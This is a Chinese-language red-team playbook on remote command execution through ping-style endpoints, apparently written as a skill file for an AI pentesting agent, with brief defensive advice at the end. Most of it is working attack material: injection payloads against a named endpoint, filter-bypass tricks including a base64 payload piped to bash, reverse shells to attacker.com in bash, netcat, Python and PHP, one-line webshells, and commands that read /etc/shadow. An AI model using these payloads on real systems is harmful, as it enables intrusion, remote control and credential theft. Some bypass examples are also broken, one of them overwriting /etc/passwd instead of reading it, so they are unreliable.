# RCE 漏洞专项

> 基于《安美数字酒店宽带运营系统存在命令执行漏洞.pdf》内容整理，覆盖 RCE（远程命令执行）漏洞的高频利用手法。

---

## 一、RCE 漏洞原理

### 1.1 核心原理

**RCE（Remote Code Execution）**：攻击者可以在目标服务器上执行任意系统命令。

**常见 RCE 场景**：
| 功能点 | 请求类型 | 危害等级 |
|----------|----------|----------|
| **Ping 功能** | GET/POST | 高危 |
| **Traceroute 功能** | GET/POST | 高危 |
| **DNS 查询功能** | GET/POST | 高危 |
| **文件压缩功能** | POST | 高危 |
| **邮件发送功能** | POST | 高危 |

### 1.2 漏洞成因

1. **输入未过滤**：服务端未过滤用户输入的特殊字符（如 `|`、`;`、`&&`、`$()`）
2. **直接拼接命令**：使用 `system()`、`exec()`、`passthru()` 等函数直接拼接用户输入
3. **反序列化**：Java、PHP、Python 反序列化漏洞导致 RCE

---

## 二、RCE 漏洞挖掘技巧

### 2.1 信息收集

**目标**：找到可以执行系统命令的功能点（Ping、Traceroute、DNS 查询等）

**常见功能点**：
| 功能点 | 请求类型 | 危害等级 |
|----------|----------|----------|
| **Ping 功能** | GET/POST | 高危 |
| **Traceroute 功能** | GET/POST | 高危 |
| **DNS 查询功能** | GET/POST | 高危 |
| **文件压缩功能** | POST | 高危 |
| **邮件发送功能** | POST | 高危 |

### 2.2 漏洞测试

**步骤1：抓取请求包**
```
使用 Burp Suite 抓取 Ping 功能的请求包：
POST /manager/radius/server_ping.php HTTP/1.1
Cookie: session=xxx
Content-Type: application/x-www-form-urlencoded

ip=127.0.0.1
```

**步骤2：测试 RCE Payload**
```
原始请求：
ip=127.0.0.1

Payload 1（管道符）：
ip=127.0.0.1|id

Payload 2（分号）：
ip=127.0.0.1;id

Payload 3（逻辑与）：
ip=127.0.0.1&&id

Payload 4（命令替换）：
ip=127.0.0.1$(id)

Payload 5（反引号）：
ip=127.0.0.1`id`
```

**步骤3：观察响应**
```
如果响应中包含：
uid=0(root) gid=0(root) groups=0(root)

即存在 RCE 漏洞！
```

---

## 三、RCE 绕过技巧

### 3.1 空格绕过

**场景**：服务端过滤空格（` `），导致 Payload 无法执行。

**绕过手法**：
```
1. ${IFS} 代替空格：
   ip=127.0.0.1|cat${IFS}/etc/passwd

2. < 代替空格：
   ip=127.0.0.1|cat</etc/passwd

3. > 代替空格：
   ip=127.0.0.1|cat>/etc/passwd

4. Tab 代替空格：
   ip=127.0.0.1|cat	/etc/passwd
```

### 3.2 关键词绕过

**场景**：服务端过滤关键词（如 `cat`、`/etc/passwd`），导致 Payload 无法执行。

**绕过手法**：
```
1. 变量拼接：
   ip=127.0.0.1|a=c;t$acat /etc/passwd

2. 单引号：
   ip=127.0.0.1|ca''t /etc/passwd

3. 双引号：
   ip=127.0.0.1|ca""t /etc/passwd

4. 反斜杠：
   ip=127.0.0.1|c\at /etc/passwd

5. 通配符：
   ip=127.0.0.1|/bin/c?t /etc/passwd

6. Base64 编码：
   ip=127.0.0.1|echo "Y2F0IC9ldGMvcGFzc3dk" | base64 -d | bash
```

### 3.3 限长绕过

**场景**：服务端限制输入长度（如最多 20 个字符），导致无法执行完整命令。

**绕过手法**：
```
1. 使用短命令：
   ip=127.0.0.1|id

2. 使用变量：
   a=id; $a

3. 使用文件：
   echo "id" > /tmp/x; chmod +x /tmp/x; /tmp/x
```

---

## 四、RCE 漏洞利用

### 4.1 反弹 Shell

**Payload**：
```
1. Bash 反弹：
   bash -i >& /dev/tcp/attacker.com/4444 0>&1

2. Netcat 反弹（直接）：
   nc attacker.com 4444 -e /bin/bash

3. Netcat 反弹（管道）：
   nc attacker.com 4444 | /bin/bash | nc attacker.com 4445

4. Python 反弹：
   python -c 'import socket,subprocess,os; s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.connect(("attacker.com",4444)); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2); p=subprocess.call(["/bin/bash","-i"]);'

5. PHP 反弹：
   php -r '$sock=fsockopen("attacker.com",4444); exec("/bin/bash -i <&3 >&3 2>&3");'
```

**攻击者监听**：
```
# 攻击者机器上执行：
nc -lvp 4444
```

### 4.2 写入 WebShell

**Payload**：
```
1. PHP WebShell：
   echo "<?php @eval($_POST['cmd']); ?>" > /var/www/html/shell.php

2. JSP WebShell：
   echo "<%Runtime.getRuntime().exec(request.getParameter(\"cmd\"));%>" > /var/www/html/shell.jsp

3. ASPX WebShell：
   echo "<%@ Page Language=\"C#\" %><%System.Diagnostics.Process.Start(\"cmd\",\"/c \"+Request[\"cmd\"]);%>" > /var/www/html/shell.aspx
```

### 4.3 读取敏感文件

**Payload**：
```
1. 读取 /etc/passwd：
   cat /etc/passwd

2. 读取 /etc/shadow（需要 root 权限）：
   cat /etc/shadow

3. 读取数据库配置文件：
   find / -name "config.php" 2>/dev/null | xargs cat
```

---

## 五、与其他 Skill 的协同

### 5.1 协同矩阵

| 协同 Skill | 协同方式 | 典型场景 |
|------------|----------|----------|
| **api-tester** | RCE 接口测试 | 测试 /api/ping、/api/traceroute 等接口 |
| **js-reverse-mcp** | 前端 JS 中查找 RCE 端点 | 在 JS 文件中搜索 ping、traceroute 等关键词 |
| **pentest-workflow** | 作为 Phase 2 的测试项 | 在测试阶段，优先测试 RCE 漏洞 |
| **memory** | RCE 绕过技巧录入 | 发现新的 RCE 绕过手法，录入 `06_vuln/` |

### 5.2 典型工作流

```
[目标：某教育 SRC]

Step 1：信息收集
    ↓
    找到 Ping 功能点
    ↓
    抓取 Ping 请求包

Step 2：漏洞测试（按优先级）
    ↓
    1. 测试 RCE Payload（|id、;id、&&id）
    ↓
    2. 如果失败，尝试绕过（空格绕过、关键词绕过）
    ↓
    3. 如果成功，利用 RCE（反弹 Shell、写入 WebShell）

Step 3：漏洞利用
    ↓
    反弹 Shell 到攻击者机器
    ↓
    读取敏感文件（/etc/passwd、数据库配置文件）

Step 4：报告编写
    ↓
    归档至 work-space/[目标]/findings/
```

---

## 六、实战技巧总结

### 6.1 高效挖掘流程

```
1. 注册账号，登录目标网站
2. 遍历所有功能点，找到可以执行系统命令的点（Ping、Traceroute、DNS 查询等）
3. 抓取请求包
4. 测试 RCE Payload（|id、;id、&&id）
5. 如果成功，利用 RCE（反弹 Shell、写入 WebShell）
6. 如果失败，尝试绕过（空格绕过、关键词绕过、限长绕过）
7. 所有方法都失败 → 放弃，换下一个目标
```

### 6.2 高频漏洞类型速查

| 漏洞类型 | 测试难度 | 赏金 | 出现频率 |
|----------|----------|------|----------|
| Ping 功能 RCE | ⭐⭐⭐ | 严重 5000-50000 元 | ⭐⭐⭐⭐ |
| Traceroute 功能 RCE | ⭐⭐⭐ | 严重 5000-50000 元 | ⭐⭐ |
| DNS 查询功能 RCE | ⭐⭐⭐ | 严重 5000-50000 元 | ⭐⭐ |
| 文件压缩功能 RCE | ⭐⭐⭐⭐ | 严重 5000-50000 元 | ⭐⭐ |
| 邮件发送功能 RCE | ⭐⭐⭐ | 严重 5000-50000 元 | ⭐⭐ |

---

## 七、防御建议

### 7.1 服务端防护

1. **输入过滤**：
   - 禁止输入中包含特殊字符（如 `|`、`;`、`&&`、`$()`）
   - 使用白名单过滤（如：只允许 IP 地址）

2. **使用安全函数**：
   - 使用 `escapeshellarg()` 或 `escapeshellcmd()` 过滤输入
   - 避免使用 `system()`、`exec()`、`passthru()` 等危险函数

3. **最小权限原则**：
   - Web 服务器以低权限用户运行（如：`www-data`、`nobody`）
   - 禁止以 `root` 权限运行 Web 服务器

4. **WAF 防护**：
   - 使用云 WAF（如：阿里云 WAF、腾讯云 WAF）
   - 使用本地 WAF（如：ModSecurity）

### 7.2 客户端防护

1. **前端禁用危险功能**：
   - 增加攻击难度（但无法防止 Burp 抓包）

2. **敏感操作需要二次确认**：
   - Ping 功能需要输入验证码或短信验证码

---

**版本**：v1.0  
**最后更新**：2026-06-15  
**作者**：RedTeam Skill System（基于《RCE》PDF 内容）  
**状态**：✅ 已完成
